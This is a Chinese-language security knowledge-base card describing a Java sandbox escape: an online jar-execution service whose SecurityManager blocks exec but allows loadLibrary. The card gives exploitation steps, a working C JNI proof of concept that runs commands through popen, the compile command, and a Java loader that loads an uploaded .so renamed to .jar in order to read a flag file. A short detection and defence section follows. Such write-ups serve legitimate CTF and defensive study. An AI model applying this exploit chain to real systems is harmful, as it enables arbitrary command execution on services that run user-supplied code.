---
id: web-java-rce-securitymanager-loadlibrary-so-jar-suffix
title: 在线 jar 执行沙箱只禁 exec 但授予 loadLibrary：上传 .so 改名 .jar，外部 jar 以 System.load + native 方法 popen 执行命令
type: scenario
domain: web
path: web/java/rce
technique: java-securitymanager-loadlibrary-jni-so-masquerade-command-exec
tags:
- web
- java
- rce
- sandbox-escape
- jni
- securitymanager
- file-upload
- native
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1122
  verified_at: '2026-12-13T05:39:26+08:00'
  notes: 已对照原文核对；SecurityManager 禁 exec、放行 loadLibrary、上传仅校验 .jar 后缀、System.load 加载改名 so 再 native popen 与原文及图04/05回显一致，无版本信息不填 affected_versions，无比赛名
url: /docs/web/java/rce/web-java-rce-securitymanager-loadlibrary-so-jar-suffix/
draft: false
kb_aliases:
- SecurityManager 绕过 loadLibrary
- .so 改名 .jar 上传
- System.load 加载上传的原生库
- JNI native popen 绕 SecurityManager
- jar 执行服务沙箱逃逸
---

## 一句话结论

在线"上传 jar 并执行 `java -jar` 并回显"的服务常以 SecurityManager + policy 限制命令执行，表现为 `AccessControlException: access denied ("java.io.FilePermission" "<>" "execute")`；但若策略同时授予上传目录读权限与实际存在的 `loadLibrary.*` 权限，则可上传一个**改名为 `.jar` 的恶意 `.so`**（上传只校验扩展名），再上传并执行一个外部 jar：其静态块 `System.load("/…/uploads/evil.jar")` 加载该原生库，调用声明的 `native` 方法在 C 层 `popen` 执行命令，完全绕过 Java 层的 exec 权限检查。

## 原理

- **SecurityManager 按操作类型逐个检查**：`Runtime.exec`/`ProcessBuilder` 需要 `FilePermission "…" "execute"`，被 policy 拒绝就抛 AccessControlException；而 `System.load` 走的是 `RuntimePermission "loadLibrary.<name>"` 与文件读权限的检查，两者是独立授权。只要策略里放开了带通配的 `loadLibrary.*`（或未显式禁止），原生库就能加载。
- **JNI 代码不受 Java 权限模型约束**：`.so` 加载后在 native 方法里直接调用 libc 的 `popen/system`，发生在同一进程但完全绕过 SecurityManager——它只拦截 Java API 调用，不拦截 native 库内部行为。因此"能加载自定义原生库"等价于"能执行任意命令"。
- **上传后缀与加载后缀解耦**：上传接口只检查文件扩展名（允许 `.jar`），而 `System.load` 只要求路径存在、是合法动态库，不关心文件名后缀；把 `evil.so` 改名为 `evil.jar` 上传即可同时满足"上传放行"与"加载成功"。
- **JNI 命名约束**：C 侧导出符号必须是 `Java_<包名>_<类名>_<方法名>`（点换下划线），与外部 jar 中 `public static native String eval(String cmd);` 的声明一一对应；也可改用通用导出 `JNI_OnLoad`，在加载瞬间直接执行命令、无需声明 native 方法。

## 触发条件

- Web 应用提供 jar 上传 + "执行指定 jar" 功能，命令形如 `java -Djava.security.manager -Djava.security.policy=... -jar uploads/<name>.jar`，并回显 stdout/stderr。
- SecurityManager 已开启；exec 被拒绝（可用普通 Runtime.exec jar 探测报错确认），而策略允许读上传目录并允许 `loadLibrary.*`。
- 上传接口只做扩展名/Content-Type 校验，允许 `.jar`；上传目录路径可预测或可回显。
- JNI 库架构需与 JVM 一致（如 x86_64 Linux 用 `-shared -fPIC` 编译）。

## 利用步骤

1. 上传一个内容为 `Runtime.getRuntime().exec("id")` 的普通 jar 并执行，观察输出：出现 `java.security.AccessControlException: access denied ("java.io.FilePermission" "<>" "execute")`，确认 SecurityManager 在拦 exec、且标准输出可见。
2. 测试权限边界：上传/执行只做文件读、`System.getProperty`、`Files.list(uploads)` 的 jar，确认上传目录可读；再试 `System.load(上传的库)` 是否被拒，确认 loadLibrary 是否放开。
3. 编写 C 库：实现 `Java_com_example_DemoCodeManager_eval(JNIEnv*, jclass, jstring)`，用 `popen` 执行参数命令并 `fgets` 读回输出，`NewStringUTF` 返回；`gcc -shared -fPIC -I$JAVA_HOME/include -I$JAVA_HOME/include/linux -o evil.so evil.c` 编译。
4. 把 `evil.so` 改名为 `EvilCodeManager.jar` 上传（绕过扩展名限制，落地到 uploads）。
5. 编写外部 jar：类 `com.example.DemoCodeManager` 声明 `public static native String eval(String cmd);`，static 块 `System.load("/var/www/html/uploads/EvilCodeManager.jar");`；`Main` 调用 `DemoCodeManager.eval("cat /secretFlag*.txt")` 并打印。
6. 打包上传外部 jar 并通过"执行 jar"功能运行，读取回显中的命令输出/flag。

## PoC

C 侧（节选）：

```c
#include <jni.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

JNIEXPORT jstring JNICALL Java_com_example_DemoCodeManager_eval
  (JNIEnv *env, jclass cls, jstring cmd) {
    const char *c = (*env)->GetStringUTFChars(env, cmd, 0);
    FILE *fp = popen(c, "r");
    char buf[4096] = {0};
    size_t n = fread(buf, 1, sizeof(buf) - 1, fp);
    pclose(fp);
    (*env)->ReleaseStringUTFChars(env, cmd, c);
    return (*env)->NewStringUTF(env, buf);
}
```

Java 侧（外部 jar，节选）：

```java
package com.example;

public class DemoCodeManager {
    static { System.load("/var/www/html/uploads/EvilCodeManager.jar"); } // 实为 evil.so
    public static native String eval(String cmd);
}

// Main: System.out.println(DemoCodeManager.eval("cat /secretFlag*.txt"));
```

打包后先上传改名 so，再上传外部 jar 并执行；收尾可删除两条上传记录。

## 变体与关联

- **JNI 通用入口**：不想声明 native 方法时，导出 `JNI_OnLoad` 在加载瞬间执行载荷，见 [[web-java-rce-jni-onload-export-load-time-exec]]。
- **JNI popen 基础手法**：自定义 `native exec` + C `popen` 的完整写法见 [[web-java-rce-custom-jni-native-popen-exec]]；本卡补充的是"SecurityManager 只拦 exec、放行 loadLibrary"这一沙箱逃逸前提与上传后缀伪装。
- **其他 System.load 入口**：白名单后缀绕过直接调 `System.load('/tmp/uploads/rce.so')` 的场景见 [[web-java-rce-job-invoketarget-whitelist-suffix-system-load-so]]。
- **边界**：policy 若未授予或显式禁止 `loadLibrary.*`，本链失败；JVM 若禁用 JNI/使用容器 seccomp 或只读文件系统，需另寻路径；`.so` 与目标 libc/架构不匹配时加载报错，可用 `file`/`uname -m` 判定。

## 检测与防御

- **检测**：上传目录出现非 jar 魔数（`PK\x03\x04` 之外，如 ELF `\x7fELF`）的 `.jar` 文件；`java` 进程加载上传目录下的库（`/proc/<pid>/maps` 可见）；执行日志出现 `AccessControlException` 后紧跟成功命令回显。
- **防御**：不要在线执行用户上传的 jar；SecurityManager 已弃用且无法可靠隔离，应使用容器/低权限用户/只读挂载/seccomp 做进程级隔离并禁用 JNI；上传校验文件魔数与内容而非扩展名，禁止可执行文件落地；限制 `loadLibrary` 与上传目录的执行/映射权限。
